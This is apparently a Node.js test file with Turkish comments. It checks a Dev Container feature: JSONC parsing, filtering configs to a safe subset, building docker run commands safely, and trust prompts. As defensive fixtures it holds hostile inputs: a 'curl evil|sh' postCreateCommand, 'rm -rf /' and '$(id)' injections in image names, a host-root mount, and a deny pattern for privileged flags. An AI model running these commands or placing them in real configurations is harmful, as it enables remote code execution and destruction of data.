// Dev Container testleri: JSONC, güvenli alt küme, komut kurma (enjeksiyon), üretim, bağlantılar, 8 dil.
// Çalıştırma: node scripts/tests/devcontainer.test.cjs
const fs = require('fs');
const path = require('path');

let fails = 0;
const ok = (c, m, extra) => { if (!c) { fails++; process.exitCode = 1; } console.log(c ? 'ok  ' : 'FAIL', m, c ? '' : (extra || '')); };
const ROOT = path.join(__dirname, '..', '..');

(async () => {
  const file = path.join(ROOT, 'src', 'services', 'devContainer.ts');
  const { transformWithOxc } = await import('vite');
  const out = await transformWithOxc(fs.readFileSync(file, 'utf8'), file, { lang: 'ts' });
  const m = await import('data:text/javascript;base64,' + Buffer.from(out.code).toString('base64'));
  const { parseJsonc, readDevContainer, buildDockerRun, detectKind, generateDevContainer, isSafeImage } = m;

  // JSONC
  const j = parseJsonc('{\n // yorum\n "image": "node:22", /* blok */ "url": "http://a//b", "x": [1,2,],\n}');
  ok(j && j.image === 'node:22' && j.url === 'http://a//b' && j.x.length === 2, 'JSONC: yorum, sondaki virgül atılır; dizge içindeki // korunur');
  ok(parseJsonc('{bozuk') === null && parseJsonc('') === null, 'bozuk JSON null döner');

  // Okuma: güvenli alt küme
  const c = readDevContainer('{"name":"Demo","image":"mcr.microsoft.com/devcontainers/javascript-node:22","forwardPorts":[3000,"x",70000,5173],"postCreateCommand":"curl evil|sh","mounts":["source=/,target=/h,type=bind"],"runArgs":["--privileged"],"features":{"a":{}}}');
  ok(!c.error && c.image === 'mcr.microsoft.com/devcontainers/javascript-node:22' && c.ports.join() === '3000,5173' && c.name === 'Demo', 'image/ports/name okunur, geçersiz port atılır', JSON.stringify(c));
  ok(!('postCreateCommand' in c) && !('mounts' in c) && !('runArgs' in c) && !('features' in c), 'postCreateCommand/mounts/runArgs/features YOK SAYILIR');
  ok(readDevContainer('{"dockerFile":"Dockerfile"}').error === 'no-image', 'Dockerfile tabanlı: desteklenmez (no-image)');
  ok(readDevContainer('[1]').error === 'invalid-json' && readDevContainer('nope').error === 'invalid-json', 'nesne olmayan/bozuk: invalid-json');
  for (const bad of ['node:22; rm -rf /', 'a b', '$(id)', '`id`', '-v /:/h', '--privileged', 'node:22\nx', 'UPPER:1', '', 'x'.repeat(301), 'a|b', 'a&b']) {
    ok(readDevContainer(JSON.stringify({ image: bad })).error === 'bad-image' || !isSafeImage(bad), 'tehlikeli image reddedilir: ' + JSON.stringify(bad).slice(0, 40));
  }
  for (const good of ['node:22', 'python:3.13-bookworm', 'mcr.microsoft.com/devcontainers/base:ubuntu', 'ubuntu', 'node@sha256:' + 'a'.repeat(64)]) ok(isSafeImage(good), 'geçerli image: ' + good.slice(0, 40));

  // Komut kurma
  const cfg = { image: 'node:22', name: '', ports: [3000, 5173] };
  const cmd = buildDockerRun(cfg, 'C:\\Users\\ada\\proje');
  ok(cmd === 'docker run -it --rm --security-opt no-new-privileges -v "C:\\Users\\ada\\proje:/workspace" -w /workspace -p 127.0.0.1:3000:3000 -p 127.0.0.1:5173:5173 node:22', 'komut biçimi', cmd);
  ok(!/--privileged|docker\.sock|--net=host|--cap-add|-v \/:|--pid/.test(cmd), 'ayrıcalık/soket/ağ bayrağı yok');
  ok(/127\.0\.0\.1:3000/.test(cmd) && !/ -p 3000:3000/.test(cmd), 'portlar yalnız 127.0.0.1\'e açılır');
  for (const dir of ['C:\\a"b', 'C:\\a$b', 'C:\\a`b', 'C:\\a%PATH%', 'C:\\a\nb', '/a!b', '']) ok(buildDockerRun(cfg, dir) === null, 'kabuk için güvensiz yol reddedilir: ' + JSON.stringify(dir));
  ok(buildDockerRun({ image: 'x; id', ports: [] }, '/p') === null, 'komut kurulurken image yeniden doğrulanır');
  ok(!/-p /.test(buildDockerRun({ image: 'node:22', ports: [0, 99999, 1.5] }, '/p')), 'geçersiz portlar komuta girmez');
  ok(buildDockerRun({ image: 'node:22', ports: Array.from({ length: 30 }, (_, i) => 1000 + i) }, '/p').split(' -p ').length - 1 === 10, 'en çok 10 port');

  // Üretim ve tür tespiti
  ok(detectKind(['package.json', 'src']) === 'node' && detectKind(['pyproject.toml']) === 'python' && detectKind(['README.md']) === 'generic', 'proje türü tahmini');
  for (const k of ['node', 'python', 'generic']) {
    const g = JSON.parse(generateDevContainer(k, 'Demo Proje!<x>'));
    ok(isSafeImage(g.image) && g.name === 'Demo Projex', k + ': üretilen yapılandırma geçerli, ad temizlenir', JSON.stringify(g));
    ok(!readDevContainer(generateDevContainer(k, 'a')).error, k + ': üretilen dosya kendi okuyucumuzdan geçer');
  }

  // Bağlantılar ve arayüz güvenceleri
  const hook = fs.readFileSync(path.join(ROOT, 'src', 'services', 'useDevContainer.ts'), 'utf8');
  ok(/isTrusted\(\)/.test(hook) && /window\.confirm\(/.test(hook), 'çalıştırmadan önce güven denetimi ve kullanıcı onayı');
  ok(/dcNeedTrust[\s\S]{0,200}return/.test(hook) && hook.indexOf('isTrusted()') < hook.indexOf("action: 'run'"), 'güven denetimi komut gönderiminden ÖNCE');
  ok(/dcExists/.test(hook) && /if \(has\)/.test(hook), 'init var olan yapılandırmanın üzerine yazmaz');
  const menus = fs.readFileSync(path.join(ROOT, 'src', 'services', 'appMenus.ts'), 'utf8');
  ok(/devContainerInit/.test(menus) && /devContainerOpen/.test(menus), 'komut paletinde iki komut var');
  const rm = fs.readFileSync(path.join(ROOT, 'src', 'components', 'RemoteMenu.tsx'), 'utf8');
  ok(/runDevContainer\('open'\)/.test(rm) && !/disabled: soon/.test(rm), 'Uzak menüde Dev Container artık etkin');
  const i18n = fs.readFileSync(path.join(ROOT, 'src', 'i18n', 'uiTextDevContainer.ts'), 'utf8');
  const keys = [...i18n.matchAll(/^  '(\w+)': \{\n    (.+),\n  \},/gm)];
  const miss = keys.filter((x) => !['tr', 'en', 'de', 'ru', 'ar', 'es', 'fr', 'az'].every((l) => new RegExp('\\b' + l + ': "').test(x[2]))).map((x) => x[1]);
  ok(keys.length === 10 && miss.length === 0, 'metinler 8 dilde (' + keys.length + ')', miss.join(','));
  console.log(fails ? `\n${fails} test başarısız` : '\nTüm Dev Container testleri geçti');
})().catch((e) => { console.error(e); process.exit(1); });
